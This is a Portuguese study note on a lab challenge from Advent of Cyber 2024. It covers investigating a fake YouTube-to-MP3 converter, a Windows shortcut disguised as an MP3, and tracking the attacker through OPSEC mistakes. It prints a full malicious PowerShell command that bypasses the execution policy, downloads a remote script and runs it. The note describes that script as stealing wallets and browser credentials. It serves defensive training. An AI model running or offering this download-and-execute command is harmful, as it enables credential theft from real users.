---
tipo: curso
notion_id: 1c3b843c69aa81de857bec3ef9976f1f
fonte_url: https://app.notion.com/p/1c3b843c69aa81de857bec3ef9976f1f
titulo_original: '1'
caminho_original:
- GDS Defence
- Cursos
- Advent of Cyber 2024
- Desafios
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.938Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/pratica
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Advent of Cyber 2024/Desafios/1 1c3b843c69aa81de857bec3ef9976f1f.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: aula
curso: Advent of Cyber 2024
modulo: Aulas e materiais
---
# Advent of Cyber 2024 - 1

[[14 - Red Team e avaliação de segurança/Cursos/Advent of Cyber 2024/00 - Curso - Advent of Cyber 2024#Aulas e materiais|Advent of Cyber 2024]]

Nome: Maybe SOC-mas music, he thought, doesn't come from a store?
Team: Purple

![[99 - Anexos/GDS Defence/attachments/e0241c68-7da5-4ca6-a86c-f74262a1785f/image.png]]

Os dedos de McSkidy voaram pelo teclado, seus olhos estreitando ao analisar o site suspeito na tela. Ela já havia visto dezenas de campanhas de malware como esta. Desta vez, a trilha levava diretamente a alguém que se autodenominava "Glitch".

"Fácil demais", ela murmurou com um sorriso irônico.

"Ainda tenho tempo", disse, inclinando-se mais para a tela. "Talvez haja mais."

Mal sabia ela que, por trás da superfície, havia algo muito mais complexo do que um simples pseudônimo de hacker. Isso era apenas o início de uma teia intricada que desvendaria tudo o que ela pensava saber.

![[99 - Anexos/GDS Defence/attachments/17ec8788-28b3-471a-8053-46ef2b5d1517/image.png]]

---

### Objetivos de Aprendizado

- Aprender como investigar arquivos de links maliciosos.
- Aprender sobre OPSEC e erros comuns de OPSEC.
- Entender como rastrear e atribuir identidades digitais em investigações cibernéticas.

---

### Conectando-se à Máquina

Antes de prosseguir, revise as perguntas no cartão de conexão exibido abaixo e inicie a máquina virtual clicando no botão "Start Machine". A VM deverá estar completamente carregada em 3 minutos. Além disso, você precisará do **AttackBox**, que pode ser iniciado clicando no botão "Start AttackBox" na parte superior da página.

---

### Investigando o Site

O site que estamos investigando é um conversor de YouTube para MP3 que está sendo amplamente compartilhado entre os organizadores do SOC-mas. Você decidiu investigar mais a fundo após ouvir relatos preocupantes sobre este site.

No **AttackBox**, acesse o site visitando o endereço IP_MACHINE no navegador.

À primeira vista, o site parece legítimo e apresentável. A página "About" até menciona que foi feito por "The Glitch". Que conveniente para facilitar nosso trabalho!

Rolando a página para baixo, há uma lista de recursos que promete ser "Segura" e "Confiável". Pela nossa experiência, isso não é muito provável.

![[99 - Anexos/GDS Defence/attachments/5c5b17ef-fa18-476d-aadd-3b7a21aa44eb/image.png]]

---

### Sites de Conversão de YouTube para MP3

Esses sites existem há bastante tempo e oferecem uma maneira conveniente de extrair áudio de vídeos do YouTube, tornando-os populares. No entanto, historicamente, esses sites têm sido associados a riscos significativos, como:

- **Malvertising**: Muitos sites contêm anúncios maliciosos que podem explorar vulnerabilidades no sistema do usuário, levando à infecção.
- **Phishing**: Usuários podem ser enganados a fornecer informações pessoais ou sensíveis por meio de ofertas ou pesquisas falsas.
- **Malware embutido**: Alguns conversores podem vir acompanhados de malware, enganando os usuários para executá-lo sem saber.

---

### Obtendo "músicas"

Vamos descobrir o que este site tem reservado para nós. Insira qualquer link do YouTube no formulário de busca e clique no botão "Convert". Depois, selecione a opção mp3 ou mp4 para baixar o arquivo para análise. Por exemplo, podemos usar [**https://www.youtube.com/watch?v=dQw4w9WgXcQ**](https://www.youtube.com/watch?v=dQw4w9WgXcQ), um clássico.

Após o download, navegue até a pasta **Downloads** ou, no caso do AttackBox, até o diretório **/root/**. Localize o arquivo **download.zip**, clique com o botão direito e selecione "Extract To". Confirme no botão **Extract**.

Agora, veremos dois arquivos extraídos: **song.mp3** e **somg.mp3**.

![[99 - Anexos/GDS Defence/attachments/3b6fde7d-b44c-463e-b122-7030551ff0fd/image.png]]

---

### Analisando os Arquivos

1. **Arquivo 1: song.mp3**
No terminal, execute o comando:
    
    ```bash
    file song.mp3
    ```
    
    Resultado:
    
    ```
    song.mp3: Audio file with ID3 version 2.3.0, contains:MPEG ADTS, layer III, v1, 192 kbps, 44.1 kHz, Stereo
    ```
    
    Nenhuma anormalidade aqui. Apenas um arquivo MP3.
    
2. **Arquivo 2: somg.mp3**
    
    ```bash
    file somg.mp3
    ```
    
    Resultado:
    
    ```
    somg.mp3: MS Windows shortcut, Item id list present, Points to a file or directory, Has Relative path, Has Working directory, Has command line arguments, Archive...
    ```
    
    Este é um **atalho do Windows** (.lnk), que pode executar comandos! Vamos inspecioná-lo usando o **ExifTool**.
    
    ```bash
    exiftool somg.mp3
    ```
    

---

### Descobrindo o Comando

No output, encontramos o seguinte comando PowerShell:

```
Command Line Arguments: -ep Bypass -nop -c "(New-Object Net.WebClient).DownloadFile('https://raw.githubusercontent.com/MM-WarevilleTHM/IS/refs/heads/main/IS.ps1','C:\ProgramData\s.ps1'); iex (Get-Content 'C:\ProgramData\s.ps1' -Raw)"
```

---

### Detalhes do Script PowerShell

Este comando faz o seguinte:

1. Desativa restrições do PowerShell com os flags **ep Bypass -nop**.
2. Baixa o arquivo malicioso **IS.ps1** de um servidor remoto.
3. Executa o script baixado.

Analisando o script, ele busca roubar informações sensíveis como carteiras de criptomoedas e credenciais de navegadores, enviando os dados a um servidor C2.

---

### OPSEC

O erro de OPSEC ocorre quando **M.M.** deixou rastros, como a assinatura:

**"Created by the one and only M.M."**

Pesquisando no GitHub, encontramos a identidade do atacante associada a repositórios públicos, incluindo comentários e commits.

---

**Erros comuns de OPSEC** incluem:

- Reutilização de usernames e e-mails.
- Metadados identificáveis em arquivos.
- Postagens públicas com informações pessoais.
- Falha ao usar VPNs ou proxies.

![[99 - Anexos/GDS Defence/attachments/09bef900-ce0b-42f4-b915-42c6a767959f/image.png]]

---

### Conclusão

A investigação revelou que Glitch era um disfarce para as atividades de **M.M.**, cujos erros de OPSEC permitiram a rastreabilidade.

---

**Perguntas do desafio:**

1. **Autor do arquivo song.mp3**: 

![[99 - Anexos/GDS Defence/attachments/acc52182-da11-4238-8fd4-12294da7b9d1/image.png]]

1. **URL do servidor C2**: ****://******./***.
2. **Quem é M.M.?** (Ver GitHub para detalhes).
3. **Número de commits no repositório do problema**: * (Responda com o número encontrado).
